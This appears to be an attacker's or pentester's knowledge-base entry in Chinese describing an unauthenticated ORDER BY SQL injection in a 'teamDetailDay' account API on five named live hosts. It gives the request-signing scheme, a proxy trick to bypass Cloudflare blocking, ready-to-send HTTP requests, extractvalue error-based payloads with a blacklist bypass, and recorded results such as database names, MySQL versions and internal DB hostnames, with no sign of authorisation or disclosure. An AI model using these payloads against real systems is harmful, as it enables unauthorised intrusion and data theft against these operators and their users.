# 五个品牌备用账户网关 acc.*：teamDetailDay sort 未授权 ORDER BY 注入

> 技术原理与 Python 脚本骨架见 **KB 590** `nb9game-cc-account-api-teamdetailday-sort-order-by-sqli`；
> 本条只记录本批 5 台实例的入口形态、签名口径、实例归属与实测指纹。

## 0. 指纹与入口形态（两套前缀）

同代码 cc-account-api（PHP webman/workerman + illuminate/database + PDO，源站目录 `/cc-account-api`），但部署前缀不同：

| 主机 | 入口 | GET / 指纹 |
|---|---|---|
| acc.rokda7acc.com | `POST /agent/teamDetailDay` | 200 / 88B `{"code":90,"msg":"System exception occurred, please contact customer service","data":{}}` |
| acc.okddgame.org | `POST /api/agent/teamDetailDay` | 404 / 548B nginx；`GET /api/system/getInfo` → 200/31B `{"code":100,"msg":"","data":{}}` |
| acc.in7game.org | 同上 `/api` | 同上 |
| acc.mmygame.org | 同上 `/api` | 同上 |
| acc.ie777game.org | 同上 `/api` | 同上 |

先判前缀再发请求：按 590 的 `/api/agent/...` 打根级部署会 404；反之亦然。

## 1. 前置条件

- 目标 443 可达。本批均为 Cloudflare 前置；**Vultr / AS20473 出口直连回 403 / 17B `error code: 1006`**，需换非 Vultr 出口。
  实测可用：`curl.exe -k --ssl-no-revoke -x http://127.0.0.1:7890`。
- **无需**账号 / 会话 / Cookie / Token / 验证码。
- `uid` 无需真实存在：注入在 ORDER BY 解析期触发，`list` 为空不影响判定。
- 节奏：串行 **≥3.4s/发**，不并发（报错页 7KB+，CF 会拦）。
- 应用 debug 开启是本批能"一发回读"的关键。

## 2. 签名口径（唯一鉴权点，可离线计算）

```
query : ?sign = md5("") = d41d8cd98f00b204e9800998ecf8427e      # 中间件不校验该值
body  : sign = md5(f"{ms},{uid},{search}")
        例 ms=AUTO, uid=64099670, search=0
        => 97b124c04a83cfde5404e85c185bafdc
```

- 顺序必须 `ms,uid,search`；顺序错回 `sign err`。
- `sort` **不在签名覆盖范围**：改 sort 不用重算 sign。

## 3. 三发最小复现

### 3.1 基线（必做）

```http
POST /agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc.rokda7acc.com
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

期望 `200 / 53B`：

```json
{"code":0,"msg":"ok","data":{"has_more":0,"list":[]}}
```

`/api` 前缀主机把路径换成 `/api/agent/teamDetailDay`，其余完全一致。

### 3.2 注入判定（只改 sort 为 `desc'`）

`sort=desc%27`，其余（含 sign）原样不动 → 期望 `500 / ≈7.4KB`：

```
PDOException: SQLSTATE[42000]: Syntax error or access violation: 1064 ...
... near '' limit 10 offset 0
# 栈里含 /cc-account-api/vendor/illuminate/database/Connection.php
```

看到 `order by ... desc' limit 10 offset 0` 才是注入成立；只有 500 不够。

### 3.3 读数（extractvalue → 1105 XPATH 回显）

```
sort=desc,extractvalue(1,concat(0x7e,(SELECT database()),0x7e,(SELECT version())))
sort=desc,extractvalue(1,concat(0x7e,(SELECT variable_value FROM performance_schema.global_variables WHERE variable_name=0x686f73746e616d65)))
```

回显形态：`500 "XPATH syntax error: '~p4_cc-pay-center~8.0.44'"`。
单发最多 31 字符，长内容用 `substr(expr,N,31)` 递增拼接；`@@hostname`/`user()` 常被应用层黑名单静默吞掉，用 `performance_schema.global_variables` 绕（KB 639）。

## 4. 五台实例归属（2026-11-06 只读实测）

| 主机 | 当前库 | MySQL | DB hostname | 备注 |
|---|---|---|---|---|
| acc.rokda7acc.com | `p4_cc-pay-center` | 8.0.44 | `ip-172-30-0-124` | p4 租户库，本批唯一 |
| acc.okddgame.org | `cc-pay-center` | — | `ip-172-30-0-237` | 已知实例的新未授权入口 |
| acc.in7game.org | `cc-pay-center` | — | `ip-172-30-0-198` | 同上 |
| acc.mmygame.org | `cc-pay-center` | — | `ip-172-30-0-203` | 同上（同 mmyacc.com 实例） |
| acc.ie777game.org | `cc-pay-center` | — | `ip-172-30-0-101` | 同上（同 ie777acc.com 实例） |

结论：4 条已登记实例的新入口 + 1 条指向 `.124` 上 p4 租户库的新入口面。

## 5. 判据 / 证伪

**成立（三条同时）**
1. 基线 `200 / 53B / code=0 / list=[]`；
2. `sort=desc'` → `500` + `1064`，且完整 SQL 被回显（含 `desc' limit`）；
3. `extractvalue` 载荷回 `XPATH syntax error: '~...'`，多次取值互不相同。

**证伪**
- `sort=desc'` 仍 `200` 正常 list（单引号被吞 / 未拼入）；
- `extractvalue` 无 XPATH 回显（debug 关闭或函数被过滤）；
- 同载荷回显不稳定。

**误报排除**：`sort=desc,1` 与基线逐字节同形，而 `sort=desc'` 必 500 —— 用"加合法项 vs 加引号"做对照。

## 6. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| 404 | 前缀不对：`/agent/` 与 `/api/agent/` 两套都试 |
| 400 sign err | body 缺 sign 或顺序错（必须 `ms,uid,search`）；query sign 用 `md5("")` |
| 403 / 17B error 1006 | 出口被 CF 拦；换非 Vultr 出口，加 `-x` 或 socks5 |
| 200 空 list 就以为打不动 | 先加单引号；仍 200 说明参数未进 SQL（不是"无注入"的充分证据） |
| 500 但看不到 SQL | debug 关闭；改布尔/时间盲或放弃该点 |
| 只回 31 字符 | 正常，用 `substr` 分段 |

## 7. 纪律

- 只读 `SELECT` / `extractvalue`；不写库、不 DDL/DML、不堆叠语句、不 INTO OUTFILE。
- 库里的口令/token/种子不要原样落到报告正文。